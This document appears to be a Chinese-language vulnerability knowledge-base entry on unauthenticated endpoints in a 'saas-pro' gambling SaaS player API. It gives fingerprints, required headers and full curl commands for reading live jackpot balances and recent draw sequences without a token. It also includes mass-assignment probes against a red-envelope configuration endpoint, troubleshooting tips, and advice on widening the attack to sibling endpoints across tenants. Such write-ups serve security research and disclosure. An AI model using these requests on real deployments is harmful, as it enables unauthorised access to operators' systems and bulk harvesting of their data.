# saas-pro 系 H5 jack-pot/batch-get 与 redEnvelopes/configure 免鉴权读取

## 0. 适用面与前置

- 目标：saas-pro 系博彩 SaaS 的 H5 玩家端，路径形如 `/api/saas-player/**`。
- 指纹：响应头/前端可见 `saas-version: 6.2.8`、`h5v: 6.2.9.1` 等同族特征；网关要求 `Saas-Auth` 令牌（但下述两个 handler 例外）。
- 凭据：**零账号、零令牌即可**。若要跑正向对照，需一枚 `regType=1` 明文自助注册的普通 player 账号（无需实名/KYC/充值）。
- 网络：直连源站。`curl --noproxy '*'`，或 python `requests.Session().trust_env = False`。边缘常强制 TLS1.2（`--tlsv1.2 --tls-max 1.2` / `ssl_maximum_version=TLSv1.2`）。
- 头族：`Host: <主站域名>` + `Origin-Domain: <主站域名>` 必带（缺省回 59B「非法请求」）；`Identity-Type: player` 照带；`Content-Type: application/json;charset=UTF-8`。
- 频率：串行，每请求 ≥3.5s。

## 1. 主证据：匿名读实时奖池

```bash
T=<TARGET_HOST>
curl -sk --noproxy '*' --tlsv1.2 --tls-max 1.2 -X POST \
  "https://$T/api/saas-player/h5/player/jack-pot/batch-get" \
  -H "Host: $T" \
  -H "Origin-Domain: $T" \
  -H "Identity-Type: player" \
  -H "Content-Type: application/json;charset=UTF-8" \
  --data '{}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```

期望回显（HTTP 200 / 约 565B）：

```json
{"code":200,"success":true,"data":{"timestamp":"1794315966509","list":[
  {"gameLineId":53,"round":[3.13,-9.82,-0.55,-5.43,-1.8,-2.25,4.05,-9.95,8.69,3.33,6.66,-4.43,5.93,-6.5,10.82,-4.75,10.27,9.24,4.75,2.9],"amount":113410.17},
  {"gameLineId":57,"round":["...20 期..."],"amount":25442661.94},
  {"gameLineId":82,"round":["...20 期..."],"amount":98697719.61}
]}}
```

要点：`round` 为近 20 期开奖数值序列，`amount` 为当前累计奖池金额（本例三线路分别约 11.3 万 / 2544 万 / 9869 万量级）。

## 2. 三组对照（判据不能只看一条 200）

### 2.1 带令牌逐字节同构（排除"令牌无效恰好放行"）

同一请求追加：

```
Saas-Auth: bearer <player_token>
Authorization: bearer <player_token>
```

期望：HTTP 200 / 565B，与匿名响应**逐字节同构**，唯一差异是 `timestamp` 随请求时刻变化。
若匿名与带令牌的响应结构不同（如 list 为空、amount=0），本条不成立。

### 2.2 实时性对照（排除静态 JSON / 缓存）

间隔约 50s 重发同一请求，同一 `gameLineId` 的 `amount` 应自然漂移。实测：

```
gameLineId 53: 113477.39 → 113410.17
gameLineId 57: 25475411.20 → 25442661.94
```

### 2.3 阴性对照（排除网关全局放行）

同批匿名打下列端点，均应回 64B `code=10001`（缺失令牌，鉴权失败）：

- `POST /api/saas-player/.../redEnvelopes/in`
- `POST /api/saas-player/.../sgin/new/info`
- `POST /api/saas-player/.../dashboard/unlimited-agent-task/query-task-summary`

另建议打一个不存在的路径做 404 基线，确认不是 SPA 兜底。

## 3. 第二个缺口：redEnvelopes/configure 绕过 Saas-Auth 网关

```bash
curl -sk --noproxy '*' -X POST \
  "https://$T/api/saas-player/pc/marketing/redEnvelopes/configure" \
  -H "Host: $T" -H "Origin-Domain: $T" \
  -H "Content-Type: application/json;charset=UTF-8" \
  --data '{}' -w '\n[%{http_code} %{size_download}B]\n'
```

实测：`HTTP 200 / 64B`，`{"code":200,"success":true,"data":{},"msg":"暂无承载数据"}`。

- 带 mass assignment 尝试（`showMins:9999` / `joinType:1` / `countdown:1` / `isOpen:true` / `articleId:"1"` / `data:[8888,8888,8888]`）仍回同一空态，客户端字段零消费 → 说明当前活动未配置，**不代表字段正确**。
- 风险预期：一旦运营开启红包雨，该配置面（开关 / 时长 / 金额数组）将对匿名开放。默认判 positive 的同时要标注"当前为潜在面"。

## 4. 判据速查表

| 观察 | 结论 |
|---|---|
| 匿名 batch-get 200/565B 且 data.list 有 gameLineId+round+amount | 成立 |
| 带令牌响应与匿名逐字节同构（仅 timestamp 变） | 成立（非令牌失效碰巧放行） |
| 多轮 amount 自然漂移 | 成立（实时奖池，非静态缓存） |
| 同批兄弟端点全 10001 | 成立（非网关全局放行，是该 handler 自身缺校验） |
| 匿名 batch-get 回 10001 / 403，或结构不同 | 证伪 |
| redEnvelopes/configure 匿名被网关挡回 | 该子项证伪 |

## 5. 失败排查（按出现频率排序）

1. **59B「非法请求」** → 漏了 `Origin-Domain`（或 Host 与租户不匹配）。
2. **000 / 超时 / 连接重置** → 走了本机代理，或 TLS 未降到 1.2；改 `--noproxy '*'`、`--tlsv1.2 --tls-max 1.2`、降并发。
3. **返回 10001** → 打错前缀（`h5/player` 与 `pc` 前缀的 handler 不同），或该租户未启用 jack-pot。
4. **返回空 list / amount=0** → 该租户无对应游戏线路，不等于不存在漏洞；换 `gameLineId` 或换租户实例复测。
5. **body 传空** → 部分实例要求至少一个合法 JSON token，传 `{}` 最稳。

## 6. 影响与定级

- 可读：三条游戏线路的实时累计奖池金额（千万级）、近 20 期开奖数值序列，并可判断奖池发生变化的时间点。
- 不包含：玩家 PII、`balance` / `sumAssets`、任何凭据或令牌。
- 不能：直接出款、调账、伪造上分。
- 定级：**low**（纯业务/运营数据非预期暴露）。
- 加分路径（如后续需要提级）：把该读口与"营销配置匿名直读"家族的其他端点（dashboard 前缀 luck-draw-enable / query-daily-challenge-list / activity-config，saas-player 的 activitylist / plattask）合并成一份"只读白名单缺失"面清单，用同一套三态对照批量取证。

## 7. 同族关联

- kb#1265 / kb#1267：v9bhj97 同站 saas-player 营销/签到族的 Spring 异常回显与 DTO 测绘，可用来扩张本族端点字典。
- kb#568 / kb#693：dashboard-openapi 的 `get-all-agent-rule` 匿名读，属同一"白名单遗漏"模式（另一个前缀）。
- 本条新增的两个载体：`jack-pot/batch-get`（资金量级最大的读口）与 `redEnvelopes/configure`（网关缺口，当前空态）。